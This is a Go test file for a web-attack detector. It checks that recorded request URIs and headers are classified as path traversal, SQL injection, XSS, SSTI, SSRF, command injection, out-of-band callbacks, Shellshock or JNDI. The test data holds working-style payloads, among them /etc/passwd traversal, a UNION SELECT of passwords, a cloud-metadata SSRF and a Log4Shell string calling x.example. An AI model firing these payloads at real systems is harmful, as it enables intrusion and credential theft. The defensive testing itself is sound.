package detect

import (
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/lucidbit/argus-scan/internal/logs"
)

// Recorded synthetic request targets from the original regression suite.
func TestRecordedKinds(t *testing.T) {
	e := testEngine(t)
	for _, tc := range []struct{ uri, kind string }{
		{"/../../../../etc/passwd", "path-traversal"},
		{"/index.php?page=../../../../etc/passwd", "path-traversal"},
		{"/search?q=%27%20OR%201%3D1--%20", "sqli"},
		{"/search?q=%3Csvg%20onload%3Dalert(1)%3E", "xss"},
		{"/search?q=%7B%7B7*7%7D%7D", "ssti"},
		{"/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users", "sqli"},
		{"/.env", "sensitive-file"},
		{"/.git/config", "sensitive-file"},
		{"/comment?text=%3Cscript%3Ealert(1)%3C/script%3E", "xss"},
		{"/api/fetch?url=http://169.254.169.254/latest/meta-data/", "ssrf"},
		{"/ping?host=127.0.0.1%3Bid", "cmd-injection"},
		{"/render?name=%7B%7B7*7%7D%7D", "ssti"},
		{"/s?q=%27%20))%20--%20", "sqli"},
		{"/s?q=%27))%23", "sqli"},
		{"/s?q=%22/*", "sqli"},
		{"/a?u=http://x1.y-2.oast.fun/a", "oob"},
		{"/a?u=oast.fun", "oob"},
		{"/a?q={{%20%27%27.__class__.__mro__%20}}", "ssti"},
		{"/a?q={{%20a{b%20lipsum%20}}", "ssti"},
		{"/a?q={{{{%20config.items()%20}}", "ssti"},
		{"/a?q=%3Csvg/onload%3Dalert(1)%3E", "xss"},
		{"/a?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", "xss"},
		{"/a?q=%3Cbody%3E%3Cimg%20src%3Dx", "xss"},
		{"/view?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd", "path-traversal"},
	} {
		r := hit(tc.uri, curl, 0)
		if got := e.matchTarget(&r).kinds; !slices.Contains(got, tc.kind) {
			t.Errorf("%q got %v want %s", tc.uri, got, tc.kind)
		}
	}
	for _, uri := range []string{"/", "/robots.txt", "/api/v1/sync?since=5&limit=10", "/search?q=hello+world", "/blog/2026/11/hello", "/products?id=12&sort=asc", "/static/app.js", "/api/v1/version", "/a?x=1&id=2", "/healthz", "/s?q=it%27s%20fine", "/a?u=toast.fun", "/a?q={{%20name%20}}", "/a?q={{%20__class__", "/a?q={{%20a%20}}%20__class__%20}}"} {
		r := hit(uri, curl, 0)
		if got := e.matchTarget(&r).kinds; len(got) != 0 {
			t.Errorf("%q unexpected %v", uri, got)
		}
	}
}

func TestHeaderKinds(t *testing.T) {
	e := testEngine(t)
	for agent, kind := range map[string]string{
		"() { :; }; /bin/bash -c id": "cmd-injection",
		"${jndi:ldap://x.example/a}": "jndi",
	} {
		r := hit("/", agent, 0)
		if !slices.Contains(e.matchHeaders(&r), kind) {
			t.Error(kind)
		}
	}
}

func TestOptimizedMatchesEveryOriginalRule(t *testing.T) {
	input, err := os.ReadFile("../../tests/fixtures/access.log")
	if err != nil {
		t.Fatal(err)
	}
	e := testEngine(t)
	for n, text := range strings.Split(strings.TrimSpace(string(input)), "\n") {
		r, ok := logs.Parse(text)
		if !ok {
			t.Fatalf("line %d", n+1)
		}
		var want []string
		for _, rule := range attackRules {
			var value string
			switch rule.field {
			case "headers":
				continue
			case "raw":
				value = r.URI()
			case "path":
				value = r.Path
			default:
				value = payload(&r)
			}
			if rule.pattern.MatchString(value) {
				want = addKind(want, rule.kind)
			}
		}
		if got := e.matchTarget(&r).kinds; !slices.Equal(want, got) {
			t.Fatalf("line %d got %v want %v", n+1, got, want)
		}
	}
}
